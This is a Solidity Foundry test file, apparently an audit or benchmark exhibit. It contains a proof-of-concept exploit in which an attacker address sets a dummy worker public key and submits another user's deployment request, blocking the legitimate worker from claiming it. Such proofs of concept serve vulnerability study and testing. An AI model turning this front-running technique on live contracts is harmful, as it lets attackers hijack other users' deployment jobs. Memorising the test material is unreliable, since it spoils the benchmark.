// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    function _createRequest(bytes32 pid, address user) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        address attacker = address(0xA77AC);
        address legitWorker = address(0xBEEF);
        address user = address(0xCAFE);

        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createRequest(pidA, user);
        bytes32 reqB = _createRequest(pidB, user);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB)
        );
        assertFalse(okAfter, "after probe succeeded");
    }
}
